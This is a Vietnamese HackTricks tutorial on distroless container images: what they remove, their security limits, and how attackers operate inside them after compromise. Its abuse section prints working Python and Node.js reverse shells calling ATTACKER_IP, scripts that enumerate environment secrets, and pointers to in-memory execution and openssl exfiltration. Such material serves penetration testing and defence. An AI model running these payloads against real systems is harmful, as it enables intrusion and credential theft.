# <span class="translation-source-anchor" id="distroless-containers"></span>Container Distroless

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Tổng quan

Một image container **distroless** chỉ cung cấp **các thành phần runtime tối thiểu cần thiết để chạy một ứng dụng cụ thể**, đồng thời cố ý loại bỏ các công cụ thường có trong bản phân phối, chẳng hạn như trình quản lý gói, shell và nhiều tiện ích userland dùng chung. Trên thực tế, image distroless thường chỉ chứa tệp nhị phân hoặc runtime của ứng dụng, các thư viện dùng chung, gói chứng chỉ và bố cục hệ thống tệp rất nhỏ. <sup>[[1]](#references)</sup>

Điểm mấu chốt không phải là distroless tạo ra một cơ chế cô lập kernel mới. Distroless là một **chiến lược thiết kế image**. Nó thay đổi những gì có sẵn **bên trong** hệ thống tệp của container, chứ không thay đổi cách kernel cô lập container. Sự khác biệt này rất quan trọng, vì distroless tăng cường bảo mật môi trường chủ yếu bằng cách giảm những gì kẻ tấn công có thể sử dụng sau khi thực thi được mã. Nó không thay thế namespace, seccomp, capability, AppArmor, SELinux hay bất kỳ cơ chế cô lập runtime nào khác.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Vì sao Distroless tồn tại

Image distroless chủ yếu được dùng để giảm:

- kích thước image
- độ phức tạp vận hành của image
- số lượng gói và tệp nhị phân có thể chứa lỗ hổng
- số lượng công cụ hậu khai thác có sẵn theo mặc định cho kẻ tấn công

Đó là lý do image distroless phổ biến trong các môi trường triển khai ứng dụng production. Một container không có shell, không có trình quản lý gói và hầu như không có công cụ dùng chung thường dễ quản lý về mặt vận hành hơn, đồng thời khó bị lạm dụng tương tác hơn sau khi bị xâm nhập.

Một số dòng image kiểu distroless nổi tiếng gồm có:

- Image distroless của Google <sup>[[1]](#references)</sup>
- Image tối giản/tăng cường bảo mật của Chainguard <sup>[[2]](#references)</sup>

Khi kiểm tra một workload có shell hay không, hãy xác minh chính xác tag image. [Image debug Google Distroless](https://github.com/GoogleContainerTools/distroless#debug-images), bao gồm các biến thể `:debug` và `:debug-nonroot`, có shell BusyBox. Hãy dành các biến thể đó cho việc khắc phục sự cố và chọn image tương ứng không có debug cho workload production cần chạy mà không có shell.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Distroless không có nghĩa là gì

Container distroless **không**:

- tự động chạy không có quyền root
- tự động không có đặc quyền
- tự động ở chế độ chỉ đọc
- tự động được bảo vệ bằng seccomp, AppArmor hoặc SELinux
- tự động an toàn trước việc thoát khỏi container

Vẫn có thể chạy một image distroless với `--privileged`, chia sẻ namespace của máy chủ, các bind mount nguy hiểm hoặc socket runtime được mount. Trong tình huống đó, image có thể tối giản, nhưng container vẫn có thể mất an toàn nghiêm trọng. Distroless thay đổi **bề mặt tấn công ở userland**, chứ không thay đổi **ranh giới tin cậy của kernel**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Đặc điểm vận hành thường gặp

Khi xâm nhập được vào một container distroless, điều đầu tiên bạn thường nhận thấy là những giả định quen thuộc không còn đúng nữa. Có thể không có `sh`, không có `bash`, không có `ls`, không có `id`, không có `cat`, và đôi khi thậm chí không có môi trường dựa trên libc hoạt động theo cách mà các chiến thuật quen dùng của bạn kỳ vọng. Điều này ảnh hưởng đến cả tấn công lẫn phòng thủ, vì thiếu công cụ khiến việc gỡ lỗi, ứng phó sự cố và hậu khai thác trở nên khác biệt.

Các mẫu phổ biến nhất là:

- có runtime của ứng dụng, nhưng hầu như không có gì khác
- payload dựa trên shell không chạy được vì không có shell
- các lệnh một dòng thường dùng để liệt kê thông tin không chạy được vì thiếu các tệp nhị phân hỗ trợ
- các biện pháp bảo vệ hệ thống tệp như rootfs chỉ đọc hoặc `noexec` trên các vị trí tmpfs có thể ghi cũng thường được áp dụng

Sự kết hợp đó thường khiến người ta nói về việc “vũ khí hóa distroless”.

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless và hậu khai thác

Thách thức chính khi tấn công trong môi trường distroless không phải lúc nào cũng là RCE ban đầu. Thường thì điều xảy ra tiếp theo mới là thách thức. Nếu workload bị khai thác cho phép thực thi mã trong một runtime ngôn ngữ như Python, Node.js, Java hoặc Go, bạn có thể thực thi logic tùy ý, nhưng không thông qua các quy trình tập trung vào shell thông thường vốn phổ biến trên các mục tiêu Linux khác.

Điều đó có nghĩa là hậu khai thác thường chuyển sang một trong ba hướng:

1. **Dùng trực tiếp runtime ngôn ngữ sẵn có** để liệt kê thông tin môi trường, mở socket, đọc tệp hoặc triển khai thêm payload.
2. **Đưa công cụ của riêng bạn vào bộ nhớ** nếu hệ thống tệp ở chế độ chỉ đọc hoặc các vị trí có thể ghi được mount với tùy chọn `noexec`.
3. **Lạm dụng các tệp nhị phân sẵn có trong image** nếu ứng dụng hoặc các phần phụ thuộc của nó có thứ gì đó hữu ích ngoài dự kiến.

## <span class="translation-source-anchor" id="abuse"></span>Khai thác

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Liệt kê runtime hiện có

Trong nhiều container distroless không có shell, nhưng vẫn có runtime của ứng dụng. Nếu mục tiêu là dịch vụ Python thì có Python. Nếu mục tiêu là Node.js thì có Node. Điều đó thường cung cấp đủ chức năng để liệt kê tệp, đọc biến môi trường, mở reverse shell và chuẩn bị thực thi trong bộ nhớ mà không cần gọi `/bin/sh`.

Ví dụ đơn giản với Python:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Ví dụ đơn giản với Node.js:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- khôi phục các biến môi trường, thường bao gồm thông tin xác thực hoặc endpoint dịch vụ
- liệt kê hệ thống tệp mà không cần `/bin/ls`
- xác định các đường dẫn có thể ghi và các bí mật được mount

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Runtime tương tác không cần `/bin/sh`

Nếu image không chứa `sh` hoặc `bash`, reverse shell kiểu cổ điển dựa trên shell sẽ thất bại. Trong trường hợp đó, hãy mở một phiên tương tác trong runtime ngôn ngữ đã cài đặt thay vì khởi chạy một shell không tồn tại.

Ví dụ, payload Python này chuyển hướng một bảng điều khiển Python tương tác qua socket:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

Cách tương đương với Node.js có thể đánh giá JavaScript nhận được qua socket. Đây là một REPL JavaScript, không phải shell của hệ điều hành; các thao tác với hệ thống tệp, tiến trình và mạng phải được thực hiện thông qua API của Node:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Cả hai ví dụ đều cần kết nối mạng đi ra và trình thông dịch khả dụng, đồng thời chỉ cung cấp chức năng mà trình thông dịch đó hỗ trợ.

Nếu image bất ngờ có `/bin/sh`, các payload shell kinh điển có trình thông dịch hỗ trợ vẫn hữu ích. Chúng được trình bày riêng vì thực sự không phải là cách làm không cần shell:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Mẫu vòng lặp lệnh Python cũ cũng hữu ích khi có `/bin/sh` nhưng PTY tương tác không tiện. Mẫu này được giữ lại ở đây và nêu rõ sự phụ thuộc thực sự: `subprocess.run(..., shell=True)` gọi shell hệ thống nên **không** phải là kỹ thuật không dùng shell.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Ví dụ đầy đủ: Vòng lặp lệnh Python không cần shell

Nếu image có Python nhưng hoàn toàn không có shell, REPL Python cục bộ vẫn có thể hỗ trợ kiểm tra hệ thống tệp, môi trường và mạng:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Vòng lặp này không gọi `/bin/sh`. Nó đánh giá trực tiếp các biểu thức và câu lệnh Python, vì vậy các thao tác phải dùng API Python thay vì lệnh shell. Trong giới hạn đó, nó vẫn có thể cung cấp phần lớn khả năng của một shell cơ bản: liệt kê hệ thống tệp và môi trường, truy cập dữ liệu, hoạt động mạng và chuẩn bị các payload khác thông qua runtime đã cài đặt.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Thực thi công cụ trong bộ nhớ

Các image distroless thường được kết hợp với:

- `readOnlyRootFilesystem: true`
- tmpfs có thể ghi nhưng `noexec`, chẳng hạn như `/dev/shm`
- thiếu các công cụ quản lý gói

Sự kết hợp đó khiến các quy trình kiểu “tải tệp nhị phân xuống đĩa rồi chạy” trở nên không đáng tin cậy. Trong những trường hợp đó, các kỹ thuật thực thi trong bộ nhớ trở thành giải pháp chính.

Trang riêng về chủ đề này là:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Các kỹ thuật phù hợp nhất ở đó là:

- `memfd_create` + `execve` thông qua môi trường chạy tập lệnh <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Đối với dịch vụ Python, Node.js hoặc PHP, điểm xâm nhập có thể là một lỗi ứng dụng như chèn mẫu, làm nhiễm bẩn prototype hoặc đánh giá mã không an toàn. Nếu lỗi đó cho phép thực thi mã bên trong tiến trình, kỹ thuật `/proc/self/mem` có thể chạy một bộ nạp mà không cần shell hoặc tệp thực thi trên đĩa. Việc này vẫn là thực thi với danh tính của tiến trình container; để thoát khỏi container cần có thêm điểm yếu ở ranh giới runtime hoặc máy chủ. Xem các [kỹ thuật chỉ đọc/noexec/distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) để biết các điều kiện tiên quyết.

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Các tệp nhị phân có sẵn trong image

Một số image distroless vẫn chứa các tệp nhị phân cần thiết cho hoạt động, có thể hữu ích sau khi bị xâm nhập. Một ví dụ thường gặp là `openssl`, vì đôi khi ứng dụng cần công cụ này cho các tác vụ liên quan đến mã hóa hoặc TLS.

Mẫu tìm kiếm nhanh là:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Nếu có `openssl`, có thể dùng công cụ này cho:

- các kết nối TLS đi ra
- đánh cắp dữ liệu qua kênh gửi dữ liệu ra ngoài được cho phép
- lưu tạm dữ liệu tải trọng dưới dạng khối được mã hóa/giải mã

Cách khai thác cụ thể tùy thuộc vào những gì thực sự được cài đặt, nhưng ý tưởng chung là distroless không có nghĩa là “hoàn toàn không có công cụ”; mà là “có ít công cụ hơn nhiều so với image bản phân phối thông thường”.

## <span class="translation-source-anchor" id="checks"></span>Kiểm tra

Mục đích của các bước kiểm tra này là xác định xem image có thực sự là distroless trên thực tế hay không, cũng như những tệp nhị phân runtime hoặc trợ giúp nào vẫn có sẵn để khai thác hậu xâm nhập.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Những điểm đáng chú ý ở đây:

- Nếu không có shell nhưng có runtime như Python hoặc Node, hoạt động khai thác hậu xâm nhập nên chuyển sang thực thi thông qua runtime.
- Nếu hệ thống tệp gốc chỉ đọc và `/dev/shm` có thể ghi nhưng bị gắn cờ `noexec`, các kỹ thuật thực thi trong bộ nhớ sẽ trở nên hữu ích hơn nhiều.
- Nếu có các tệp nhị phân hỗ trợ như `openssl`, `busybox` hoặc `java`, chúng có thể cung cấp đủ chức năng để thiết lập quyền truy cập sâu hơn.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Cấu hình mặc định của runtime

| Phong cách hình ảnh / nền tảng | Trạng thái mặc định | Hành vi thường gặp | Các cách làm suy yếu phổ biến theo cách thủ công |
| --- | --- | --- | --- |
| Hình ảnh theo phong cách Google distroless | Thiết kế tối giản userland | Không có shell, không có trình quản lý gói, chỉ có các phần phụ thuộc của ứng dụng/thời gian chạy | thêm các lớp gỡ lỗi, shell sidecar, sao chép busybox hoặc công cụ vào |
| Hình ảnh tối giản Chainguard | Thiết kế tối giản userland | Giảm bề mặt gói, thường tập trung vào một môi trường chạy hoặc dịch vụ | dùng `:latest-dev` hoặc các biến thể gỡ lỗi, sao chép công cụ trong quá trình build |
| Các workload Kubernetes sử dụng hình ảnh distroless | Phụ thuộc vào cấu hình Pod | Distroless chỉ ảnh hưởng đến userland; tình trạng bảo mật của Pod vẫn phụ thuộc vào đặc tả Pod và các mặc định của môi trường chạy | thêm các container gỡ lỗi tạm thời, mount máy chủ, thiết lập Pod ở chế độ đặc quyền |
| Docker / Podman chạy hình ảnh distroless | Phụ thuộc vào cờ chạy | Hệ thống tệp tối giản, nhưng bảo mật môi trường chạy vẫn phụ thuộc vào các cờ và cấu hình daemon | `--privileged`, chia sẻ namespace máy chủ, mount socket môi trường chạy, bind mount máy chủ có quyền ghi |

Điểm mấu chốt là distroless là một **thuộc tính của hình ảnh**, không phải biện pháp bảo vệ trong lúc chạy. Giá trị của nó nằm ở việc giảm những gì có sẵn bên trong hệ thống tệp sau khi bị xâm nhập. Bản dựng nhiều giai đoạn là cách phổ biến để giữ công cụ build bên ngoài hình ảnh cuối cùng. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Các trang liên quan

Dành cho các kỹ thuật vượt qua hạn chế hệ thống tệp và thực thi trong bộ nhớ thường cần thiết trong môi trường distroless:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Dành cho việc lạm dụng runtime container, socket và mount vẫn áp dụng được với workload distroless:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [GoogleContainerTools - hình ảnh container Distroless](https://github.com/GoogleContainerTools/distroless)
- [2] [Tài liệu về Chainguard Images](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - trang hướng dẫn Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
